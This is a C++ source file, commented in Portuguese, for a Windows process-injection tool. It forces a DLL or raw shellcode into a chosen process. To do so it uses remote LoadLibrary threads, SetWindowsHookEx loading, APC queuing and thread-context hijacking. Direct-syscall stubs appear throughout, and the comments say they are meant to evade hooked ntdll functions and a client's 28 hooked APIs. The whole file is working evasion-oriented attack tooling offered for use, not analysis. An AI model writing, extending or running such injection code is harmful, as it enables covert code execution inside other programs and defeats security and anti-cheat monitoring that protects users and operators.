// mo-inject.cpp — injecao user-mode via LoadLibrary remoto.
// SEM driver, SEM BYOVD: OpenProcess + VirtualAllocEx + WriteProcessMemory + CreateRemoteThread.
// Uso: mo-inject.exe <pid|nome.exe> <dll>
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "syscalls.h"   // stubs de syscall direta (SysWhispers3) - contornam os hooks da ntdll

// Stubs proprios com SSN FIXO (imm32) - sem hash, sem ler ntdll. Ver src/hv_syscalls.asm.
extern "C" {
NTSTATUS HvNtAllocateVirtualMemory(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
NTSTATUS HvNtWriteVirtualMemory(HANDLE, PVOID, PVOID, ULONG_PTR, PULONG_PTR);
NTSTATUS HvNtProtectVirtualMemory(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
NTSTATUS HvNtCreateThreadEx(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, ULONG_PTR, SIZE_T, SIZE_T, PVOID);
}

static DWORD find_pid(const char* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            if (!_stricmp(pe.szExeFile, name)) { pid = pe.th32ProcessID; break; }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

int main(int argc, char** argv) {
    if (argc < 3) { printf("uso: mo-inject.exe <pid|nome.exe> <dll>\n"); return 2; }

    DWORD pid = 0;
    if (argv[1][0] >= '0' && argv[1][0] <= '9') pid = (DWORD)strtoul(argv[1], NULL, 10);
    else pid = find_pid(argv[1]);
    if (!pid) { printf("FAIL: alvo nao encontrado (%s)\n", argv[1]); return 1; }

    HANDLE h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!h) {
        h = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                        PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
    }
    if (!h) { printf("FAIL: OpenProcess pid=%lu (err=%lu)\n", pid, GetLastError()); return 1; }

    char full[MAX_PATH];
    if (!GetFullPathNameA(argv[2], MAX_PATH, full, NULL)) { printf("FAIL: caminho invalido\n"); return 1; }
    if (GetFileAttributesA(full) == INVALID_FILE_ATTRIBUTES) { printf("FAIL: dll nao existe: %s\n", full); return 1; }

    size_t plen = strlen(full);
    int is_shellcode = (plen > 4 && !_stricmp(full + plen - 4, ".bin"));

    if (is_shellcode) {
        // modo shellcode: o blob (ex.: sRDI) mapeia a si mesmo. Nao usa o loader do Windows.
        HANDLE fh = CreateFileA(full, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
        if (fh == INVALID_HANDLE_VALUE) { printf("FAIL: shellcode nao abre (err=%lu)\n", GetLastError()); CloseHandle(h); return 1; }
        DWORD sz = GetFileSize(fh, NULL);
        void* buf = malloc(sz);
        DWORD rd = 0;
        ReadFile(fh, buf, sz, &rd, NULL);
        CloseHandle(fh);
        if (!buf || rd != sz) { printf("FAIL: leitura do shellcode\n"); CloseHandle(h); return 1; }

        SIZE_T scsz = (SIZE_T)sz + 0x1000;
        void* sc = NULL;
        NTSTATUS st = HvNtAllocateVirtualMemory(h, &sc, 0, &scsz, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (st < 0 || !sc) { printf("FAIL: Sw3NtAllocateVirtualMemory status=0x%lX\n", (unsigned long)st); free(buf); CloseHandle(h); return 1; }
        ULONG_PTR wrote2 = 0;
        st = HvNtWriteVirtualMemory(h, sc, buf, (ULONG_PTR)sz, &wrote2);
        if (st < 0 || wrote2 != (ULONG_PTR)sz) {
            printf("FAIL: Sw3NtWriteVirtualMemory status=0x%lX wrote=%llu\n", (unsigned long)st, (unsigned long long)wrote2);
            free(buf); CloseHandle(h); return 1;
        }
        free(buf);

        // METODO-HOOK: SetWindowsHookEx faz o loader DO ALVO carregar nossa DLL (sem thread, sem APC).
        // O alvo chama HvHookProc com o mesmo RVA; DllMain roda no processo dele.
        {
            HMODULE hm = LoadLibraryA("C:\\hv\\mo-client.dll");
            if (hm) {
                HOOKPROC fp = (HOOKPROC)GetProcAddress(hm, "HvHookProc");
                DWORD tid = 0;
                HWND w = NULL;
                struct Ctx { DWORD pid; DWORD tid; } cx = { pid, 0 };
                EnumWindows([](HWND hw, LPARAM lp) -> BOOL {
                    DWORD op = 0;
                    GetWindowThreadProcessId(hw, &op);
                    Ctx* c = (Ctx*)lp;
                    if (op == c->pid) { c->tid = GetWindowThreadProcessId(hw, NULL); return FALSE; }
                    return TRUE;
                }, (LPARAM)&cx);
                tid = cx.tid;
                if (fp && tid) {
                    HHOOK hk = SetWindowsHookExA(WH_GETMESSAGE, fp, hm, tid);
                    if (hk) {
                        PostThreadMessageA(tid, 0x000F, 0, 0);   // WM_PAINT: passa pelo GetMessage/PeekMessage -> dispara WH_GETMESSAGE
                        PostThreadMessageA(tid, 0x0100, 0, 0);   // WM_KEYDOWN
                        PostThreadMessageA(tid, 0x0200, 0, 0);   // WM_MOUSEMOVE
                        Sleep(200);
                        PostThreadMessageA(tid, 0x000F, 0, 0);
                        printf("HOOK pid=%lu tid=%lu instalado\n", pid, tid);
                        Sleep(2500);
                                                UnhookWindowsHookEx(hk);
                                                return 0;   // hook aplicado: nao roda APC/hijack (o alvo ja carregou a DLL)
                    } else {
                        printf("HOOK falhou SetWindowsHookEx err=%lu\n", GetLastError());
                    }
                } else {
                    printf("HOOK: sem janela/thread no alvo (tid=%lu)\n", tid);
                }
            }
        }

        // METODO-APC: nao cria thread. Entrega a shellcode como APC a threads ja existentes;
        // NtQueueApcThread/QueueUserAPC nao estao entre as 28 funcoes hookadas no cliente.
        {
            HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
            int queued = 0;
            if (snap != INVALID_HANDLE_VALUE) {
                THREADENTRY32 te;
                memset(&te, 0, sizeof(te));
                te.dwSize = sizeof(te);
                if (Thread32First(snap, &te)) {
                    do {
                        if (te.th32OwnerProcessID == pid) {
                            HANDLE ht = OpenThread(THREAD_SET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, te.th32ThreadID);
                            if (ht) {
                                if (QueueUserAPC((PAPCFUNC)sc, ht, 0)) queued++;
                                CloseHandle(ht);
                            }
                        }
                    } while (Thread32Next(snap, &te));
                }
                CloseHandle(snap);
            }
            printf("APC pid=%lu base=%p queued=%d\n", pid, sc, queued);
            if (queued > 0) Sleep(3000);
        }

        HANDLE th2 = NULL;

        // METODO-HIJACK: nao cria thread e nao usa APC (KiUserApcDispatcher esta hookado).
        // Suspende uma thread existente, aponta o RIP para a shellcode e retoma.
        {
            HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
            int hj = 0;
            if (snap != INVALID_HANDLE_VALUE) {
                THREADENTRY32 te;
                memset(&te, 0, sizeof(te));
                te.dwSize = sizeof(te);
                if (Thread32First(snap, &te)) {
                    do {
                        if (te.th32OwnerProcessID == pid) {
                            HANDLE ht = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
                            if (ht) {
                                if (SuspendThread(ht) != (DWORD)-1) {
                                    CONTEXT cx;
                                    memset(&cx, 0, sizeof(cx));
                                    cx.ContextFlags = CONTEXT_CONTROL;
                                    if (GetThreadContext(ht, &cx)) {
                                        cx.Rip = (DWORD64)(ULONG_PTR)sc;
                                        if (SetThreadContext(ht, &cx)) hj++;
                                    }
                                    ResumeThread(ht);
                                }
                                CloseHandle(ht);
                            }
                            if (hj > 0) break;
                        }
                    } while (Thread32Next(snap, &te));
                }
                CloseHandle(snap);
            }
            printf("HIJACK pid=%lu base=%p threads=%d\n", pid, sc, hj);
            if (hj > 0) Sleep(3000);
        }
        st = HvNtCreateThreadEx(&th2, THREAD_ALL_ACCESS, NULL, h, sc, NULL, 0, 0, 0, 0, NULL);
        if (st < 0 || !th2) { printf("FAIL: Sw3NtCreateThreadEx status=0x%lX\n", (unsigned long)st); CloseHandle(h); return 1; }
        WaitForSingleObject(th2, 30000);
        DWORD code2 = 0;
        GetExitCodeThread(th2, &code2);
        printf("OK-SHELLCODE pid=%lu bin=%s base=%p exit=0x%lX\n", pid, full, sc, code2);
        CloseHandle(th2);
        CloseHandle(h);
        return 0;
    }

    SIZE_T len = strlen(full) + 1;

    void* remote = VirtualAllocEx(h, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { printf("FAIL: VirtualAllocEx (err=%lu)\n", GetLastError()); CloseHandle(h); return 1; }

    SIZE_T wrote = 0;
    if (!WriteProcessMemory(h, remote, full, len, &wrote) || wrote != len) {
        printf("FAIL: WriteProcessMemory (err=%lu)\n", GetLastError());
        VirtualFreeEx(h, remote, 0, MEM_RELEASE); CloseHandle(h); return 1;
    }

    LPTHREAD_START_ROUTINE load = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    if (!load) { printf("FAIL: LoadLibraryA nao resolvido\n"); CloseHandle(h); return 1; }

    HANDLE th = CreateRemoteThread(h, NULL, 0, load, remote, 0, NULL);
    if (!th) { printf("FAIL: CreateRemoteThread (err=%lu)\n", GetLastError()); CloseHandle(h); return 1; }

    WaitForSingleObject(th, 15000);
    DWORD code = 0;
    GetExitCodeThread(th, &code);
    printf("OK pid=%lu dll=%s remote=%p LoadLibrary=0x%lX\n", pid, full, remote, code);
    CloseHandle(th);
    CloseHandle(h);
    return code ? 0 : 1;
}
